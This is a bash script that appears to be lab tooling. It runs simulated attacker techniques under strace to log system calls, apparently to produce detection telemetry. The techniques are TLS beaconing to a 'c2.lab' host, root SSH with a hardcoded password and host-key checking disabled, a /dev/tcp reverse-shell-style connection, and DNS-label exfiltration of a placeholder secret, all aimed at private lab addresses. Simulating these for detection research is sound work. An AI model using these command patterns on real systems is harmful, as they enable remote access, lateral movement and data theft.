#!/bin/bash
# Victim-side step executor. Usage: victim_steps.sh <step_id> <technique>
set -u
ID=$1
TECH=$2
OUT=/out
TRACE="strace -ttt -f -yy -e trace=connect,getsockname,write,close,sendto"
LOG="$OUT/strace_${ID}_${TECH}_victim.log"

case "$TECH" in
  tls_c2)
    $TRACE -o "$LOG" python3 - <<'PY'
import socket, ssl, time
ctx = ssl._create_unverified_context()
for i in range(3):
    s = ctx.wrap_socket(socket.socket(), server_hostname='c2.lab')
    s.connect(('10.77.250.20', 443))
    s.send(b'beacon-%d' % i)
    try:
        s.recv(16)
    except Exception:
        pass
    s.close()
    time.sleep(0.1)
PY
    ;;
  lateral_ssh)
    $TRACE -o "$LOG" sshpass -p labpass ssh \
      -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
      root@10.77.250.30 'echo lateral-marker' >/dev/null 2>&1
    ;;
  reverse_shell)
    $TRACE -o "$LOG" timeout 5 bash -c \
      'exec 3<>/dev/tcp/10.77.250.20/5555; echo revshell-marker >&3; exec 3<&-; exec 3>&-'
    ;;
  dns_exfil)
    $TRACE -o "$LOG" python3 - <<'PY'
import socket, time
secret = b'EXFILTRATED-SECRET-DATA-0123456789abcdef'
for i in range(4):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.connect(('10.77.250.20', 53))
    label = ('chunk%d.%s.exfil.lab' % (
        i, secret[i * 12:(i + 1) * 12].hex())).encode()
    s.send(label)
    s.close()
    time.sleep(0.05)
PY
    ;;
  *)
    echo "unknown victim technique: $TECH" >&2
    exit 1
    ;;
esac
